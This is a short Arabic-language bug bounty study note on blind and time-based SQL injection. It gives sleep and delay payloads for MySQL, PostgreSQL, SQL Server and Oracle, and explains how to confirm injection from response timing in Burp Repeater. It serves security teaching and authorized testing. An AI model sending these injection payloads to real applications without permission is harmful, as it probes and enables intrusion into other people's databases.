> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# ⏱️ الحقن الأعمى والزمني (Blind & Time-Based SQLi)

> **المرحلة**: 07.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $2,000 - $7,000

---

## ⚡ فحص الحقن الزمني (Time Delay Payloads)
إذا كان التطبيق لا يظهر أي أخطاء أو نصوص، أجبر قاعدة البيانات على النوم لمدة 10 ثوانٍ:

- **MySQL**:
  `' OR (SELECT 1 FROM (SELECT SLEEP(10))A)-- -`
- **PostgreSQL**:
  `' || pg_sleep(10)--`
- **Microsoft SQL Server**:
  `'; WAITFOR DELAY '0:0:10'--`
- **Oracle**:
  `' AND 1=dbms_pipe.receive_message('RDS',10)--`

إذا استغرق الطلب في Burp Repeater أكثر من 10 ثوانٍ ليعود، فهذا دليل قاطع لا يقبل الشك على وجود حقن أعمى!
